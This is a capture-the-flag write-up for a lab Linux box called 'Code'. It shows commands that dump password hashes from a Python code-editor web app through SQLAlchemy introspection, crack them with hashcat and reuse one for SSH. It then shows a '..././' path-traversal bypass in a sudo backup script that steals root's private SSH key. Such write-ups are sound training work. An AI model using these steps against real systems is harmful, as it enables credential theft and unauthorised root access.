
# Code

![code - box logo](img/code%20-%20box%20logo.png)

Code is an easy Linux box that begins with a browser-based Python code editor.  Input sanitation prevents us from jumping directly to RCE, but careful enumeration of the environment allows us to dump the password hashes for the app users.  These passwords crack, and one is reused for SSH access as the user `martin`.

The user `martin` is able to run a custom backup script as root.  This script contains a path traversal vulnerability which allows us to read the root users's private SSH key.  We can then log in and retrieve the root flag.

# Service Enumeration

An `nmap` scan shows ports 22 and 5000 open.

```
Nmap scan report for 10.129.226.195
Host is up, received reset ttl 63 (0.043s latency).
Scanned at 2025-03-22 15:04:38 EDT for 12s
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.12 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 b5:b9:7c:c4:50:32:95:bc:c2:65:17:df:51:a2:7a:bd (RSA)
| ssh-rsa AAAAB3<snip>
|   256 94:b5:25:54:9b:68:af:be:40:e1:1d:a8:6b:85:0d:01 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE<snip>
|   256 12:8c:dc:97:ad:86:00:b4:88:e2:29:cf:69:b5:65:96 (ED25519)
|_ssh-ed25519 AAAAC3<snip>
5000/tcp open  http    syn-ack ttl 63 Gunicorn 20.0.4
|_http-title: Python Code Editor
|_http-server-header: gunicorn/20.0.4
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## Port 5000: Python Code Editor

Port 5000 is serving a Python Code Editor web app.  

![code - Python Code Editor](img/code%20-%20Python%20Code%20Editor.png)

Attempting RCE directly shows that certain commands are blocked, preventing us from jumping directly to RCE.

![code - Input sanitization blocks RCE](img/code%20-%20Input%20sanitization%20blocks%20RCE.png)

Examining requests in BurpSuite shows that commands are submitted by a simple POST request, which returns JSON data.

![code - Request and response for submitting code](img/code%20-%20Request%20and%20response%20for%20submitting%20code.png)

I wrote this function to make it easier to interface with the code editor on the command line.

```bash
export TARGET=10.129.231.240

function _python () {
	curl -s \
	-X POST \
	-d "code=${1}" \
	"http://${TARGET}:5000/run_code" \
	-b "${COOKIE}" \
	| jq .output -r
}
```

![code - Setting up function to use with shell](img/code%20-%20Setting%20up%20function%20to%20use%20with%20shell.png)


![code - Using custom function to interface with code editor](img/code%20-%20Using%20custom%20function%20to%20interface%20with%20code%20editor.png)

# Foothold: Password reuse leads to SSH access as `martin`

Despite key commands being blocked, we can still use Python's [built-in functions](https://docs.python.org/3/library/functions.html) to get a better understanding of the environment.

First, I examined the output of the `globals()` function.  This returns a dictionary object, which includes an [SQL Alchemy](https://www.sqlalchemy.org) variable named `db`, leaking the location of the database at `/home/app-production/app/instance/database.db`.  We also note a User class object - this will be used later to query the database.

```bash
_python "print(globals())"
```

![code - sqlalchemy variable in memory](img/code%20-%20sqlalchemy%20variable%20in%20memory.png)

We can then use the Python built-in `dir()` function to enumerate the `db` object's properties and methods.

```bash
$ _python "print(dir(db))"      
```

```python
['Model', 'Query', 'Table', '__class__', '__delattr__', '__dict__', '__dir__', '__doc__', '__eq__', '__format__', '__ge__', '__getattr__', '__getattribute__', '__gt__', '__hash__', '__init__', '__init_subclass__', '__le__', '__lt__', '__module__', '__ne__', '__new__', '__reduce__', '__reduce_ex__', '__repr__', '__setattr__', '__sizeof__', '__str__', '__subclasshook__', '__weakref__', '_add_models_to_shell', '_app_engines', '_apply_driver_defaults', '_call_for_binds', '_engine_options', '_make_declarative_base', '_make_engine', '_make_metadata', '_make_scoped_session', '_make_session_factory', '_make_table_class', '_relation', '_set_rel_query', '_teardown_session', 'create_all', 'drop_all', 'dynamic_loader', 'engine', 'engines', 'first_or_404', 'get_engine', 'get_or_404', 'init_app', 'metadata', 'metadatas', 'one_or_404', 'paginate', 'reflect', 'relationship', 'session']
```


Using the `dir()` function, I iteratively examined the available properties and methods.  Eventually, I discovered that the `session` property has a `query()` method, which can be used to dump information from the database, including user hashes.

```bash
_python "print(dir(db.session))"
```

![code - Enumerating session properties and methods](img/code%20-%20Enumerating%20session%20properties%20and%20methods.png)

By testing different payloads and consulting the [Session.query()](https://docs.sqlalchemy.org/en/20/orm/session_api.html#sqlalchemy.orm.Session.query) documentation, I was able to produce a list of User objects.   Examining a User object with the `dir()` function shows that there are `username` and `password` properties available.  I was then able to craft a payload that would dump this information for cracking

```bash
$ _python "print(db.session.query(User).all())"
```

![code - Enumerating users from database](img/code%20-%20Enumerating%20users%20from%20database.png)

By isolating the first result, I can use the `dir()` function again to enumerate available properties.

```bash
_python "print(dir(db.session.query(User).all()[0]))"
```

![code - Enumerating User object properties](img/code%20-%20Enumerating%20User%20object%20properties.png)

I used a simple for-loop to dump hashes from the database.

```bash
_python "for user in db.session.query(User).all():
    print(f\"{user.username}:{user.password}\")"
```

![code - Dumping user hashes](img/code%20-%20Dumping%20user%20hashes.png)

Both hashes crack with Hashcat and rockyou.txt.

```bash
hashcat -m 0 --user hashes /usr/share/wordlists/rockyou.txt
```

![code - Cracking user hashes](img/code%20-%20Cracking%20user%20hashes.png)

Testing these passwords against SSH shows that `martin` can log in to the box.

```bash
nxc ssh 10.129.231.240 \
	-u development martin \
	-p develpment nafeelswordsmaster \
	--no-bruteforce \
	--continue-on-success
```

![code - martin has SSH access](img/code%20-%20martin%20has%20SSH%20access.png)

![code - SSH access as martin](img/code%20-%20SSH%20access%20as%20martin.png)

The user flag is not found in this user's home directory.

![code - No user flag in martin home dir](img/code%20-%20No%20user%20flag%20in%20martin%20home%20dir.png)

# Privesc: Path traversal in backup script

Checking what `martin` can run as root, we see that he can run a script located at `/usr/bin/backy.sh`.  This script is globally readable.

![code - commands martin can run as root](img/code%20-%20commands%20martin%20can%20run%20as%20root.png)

![code - script is globally readable](img/code%20-%20script%20is%20globally%20readable.png)

```bash
#!/bin/bash

if [[ $# -ne 1 ]]; then
    /usr/bin/echo "Usage: $0 <task.json>"
    exit 1
fi

json_file="$1"

if [[ ! -f "$json_file" ]]; then
    /usr/bin/echo "Error: File '$json_file' not found."
    exit 1
fi

allowed_paths=("/var/" "/home/")

updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")

/usr/bin/echo "$updated_json" > "$json_file"

directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')

is_allowed_path() {
    local path="$1"
    for allowed_path in "${allowed_paths[@]}"; do
        if [[ "$path" == $allowed_path* ]]; then
            return 0
        fi
    done
    return 1
}

for dir in $directories_to_archive; do
    if ! is_allowed_path "$dir"; then
        /usr/bin/echo "Error: $dir is not allowed. Only directories under /var/ and /home/ are allowed."
        exit 1
    fi
done

/usr/bin/backy "$json_file"
```

This script is a wrapper for [vdbsh/backy](https://github.com/vdbsh/backy), which is the command called by the last line.  There is some input sanitation happening that attempts to restrict backups from outside of `/var` and `/home`, as well as attempting to prevent path traversal by deleting occurrences of `../`.

We can see from the usage instructions that the script (and `backy`) accept a JSON file containing configuration information.  There is a sample in `/home/martin/backups/task.json`.

![code - original tasks file](img/code%20-%20original%20tasks%20file.png)

I copied this file to `/dev/shm/task.json` and modified it to attempt to back up the `/root` directory.

```json
{
        "destination": "/dev/shm/",
        "multiprocessing": true,
        "verbose_log": true,
        "directories_to_archive": [
                "/home/../../../root/"
        ]
}
```

![code - Malicious task](img/code%20-%20Malicious%20task.png)


With the malicious configuration saved to `/dev/shm/task.json`, I ran the script with elevated privileges.  This successfully made a globally readable root-owned backup of `/root`, which includes the root flag as well as the private SSH key for the root user.

```bash
sudo /usr/bin/backy.sh ./task.json
```

![code - Abusing backy to back up root dir](img/code%20-%20Abusing%20backy%20to%20back%20up%20root%20dir.png)

I extracted the private key and logged in as root to gain the root flag.

```bash
tar -xvf code_home_.._.._.._root_2026_February.tar.bz2 root/.ssh/id_rsa
cd root/.ssh/
chmod 600 id_rsa 
ssh -i ./id_rsa root@localhost id
```

![code - Command execution as root](img/code%20-%20Command%20execution%20as%20root.png)

```bash
ssh -i ./id_rsa root@localhost
```

![code - Successful authentication as root](img/code%20-%20Successful%20authentication%20as%20root.png)

![code - root flag](img/code%20-%20root%20flag.png)

# User flag

As root, we can retrieve the user flag from `/home/app-production/user.txt`.


![code - User flag](img/code%20-%20User%20flag.png)


# Post root: Wait a minute...

In `backy.sh`, there was a line meant to strip out path traversal:

```bash
updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("\\.\\./"; ""))' "$json_file")
```

Our payload made no adjustment for this, and yet still worked.  Why?

In the output of `backy.sh` from the previous section, we can see that the script printed a "Permission denied" error, citing line 19 from `backy.sh`.  This is the offending line from the script:

```bash
/usr/bin/echo "$updated_json" > "$json_file"
```

This line attempts to overwrite the contents of the JSON file passed in as an argument.  But if the script is running as root, why are we getting a "Permission denied" error?

It has to do with a Linux kernel security measure called [protected regular](https://docs.kernel.org/admin-guide/sysctl/fs.html#protected-regular).  [0xdf explains](https://0xdf.gitlab.io/2025/08/02/htb-code.html#protected-regular) it fairly succinctly:

>`/dev/shm`, `/tmp`, and `/var/tmp` are all world-writable, sticky directories owned by root. So when root tries ... to write to a file owned by martin in any of these dirs, it gets blocked.

So let's try to do it the "intended" way from a location like `/home/martin`.  The sanitization line deletes all occurrences of the string `../`.  This is a simple bypass, where something like `..././` becomes `../` after the substitution.  Let's adjust the payload and try it out.

```json
{
        "destination": "/dev/shm/",
        "multiprocessing": true,
        "verbose_log": true,
        "directories_to_archive": [
                "/home/..././..././..././root/"
        ]
}
```

![code - Path traversal payload](img/code%20-%20Path%20traversal%20payload.png)

![code - Abusing path traversal vulnerability](img/code%20-%20Abusing%20path%20traversal%20vulnerability.png)

The path traversal succeeded, and we can read the root flag and the root user's private SSH key.
